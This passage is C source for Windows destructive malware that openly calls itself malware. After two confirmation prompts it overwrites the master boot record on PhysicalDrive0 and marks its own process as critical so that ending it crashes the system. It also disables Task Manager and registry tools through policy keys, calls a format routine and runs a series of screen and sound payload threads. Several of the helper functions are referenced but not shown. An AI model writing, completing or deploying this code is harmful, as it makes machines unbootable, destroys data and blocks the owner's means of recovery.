    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x55, 0xAA
};
DWORD WINAPI MBRWiper(LPVOID lpParam) {
    HANDLE hDrive = CreateFileW(
        L"\\\\.\\PhysicalDrive0",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_WRITE_THROUGH,
        NULL
    );

    if (hDrive == INVALID_HANDLE_VALUE) {
        return GetLastError();
    }

    DWORD bytesReturned = 0;

    SetFilePointer(hDrive, 0, NULL, FILE_BEGIN);

    DWORD bytesWritten = 0;
    BOOL success = WriteFile(
        hDrive,
        mbr,
        sizeof(mbr),
        &bytesWritten,
        NULL
    );

    DWORD result = (success && bytesWritten == sizeof(mbr)) ? 0 : GetLastError();

    return 0;
}
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (MessageBoxA(NULL, "Run malware?", "Windows.exe", MB_YESNO | MB_ICONWARNING) == IDNO) {
        ExitProcess(0);
    }
    if (MessageBoxA(NULL, "Are you sure? This will not for epileptics and delete files!", "Windows.exe - Last Warning", MB_YESNO | MB_ICONWARNING) == IDNO) {
        ExitProcess(0);
    }
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        BOOLEAN bl; RAPdef rPriv = (RAPdef)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
        RSPICdef fCrit = (RSPICdef)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");
        if (rPriv != NULL && fCrit != NULL) { rPriv(20, TRUE, FALSE, &bl); fCrit(TRUE, NULL, FALSE); }
    }
    CreateThread(0, 0, MBRWiper, 0, 0, 0);
    BlockSystemUtility("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableTaskMgr", 1);
    BlockSystemUtility("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", "DisableRegistryTools", 1);
    BlockSystemUtility("Software\\Policies\\Microsoft\\Windows\\MMC", "RestrictToPermittedSnapIns", 1);
    Format();
    Sleep(4000);
    srand((unsigned int)GetTickCount());

    HANDLE hCircle = CreateThread(0, 0, Circle, 0, 0, 0);

    HANDLE hThread = CreateThread(0, 0, Shader1, 0, 0, 0);
    Sound1();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Payload1, 0, 0, 0);
    Sound2();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Shader2, 0, 0, 0);
    Sound3();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Payload2, 0, 0, 0);
    Sound4();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Shader3, 0, 0, 0);
    Sound5();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Payload4, 0, 0, 0);
    Sound6();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Shader4, 0, 0, 0);
    Sound7();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Payload5, 0, 0, 0);
    Sound8();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    hThread = CreateThread(0, 0, Shader6, 0, 0, 0);
    Sound9();
    TerminateThread(hThread, 0);
    CloseHandle(hThread);

    TerminateThread(hCircle, 0);
    CloseHandle(hCircle);
    ExitProcess(0);
    return 0;
}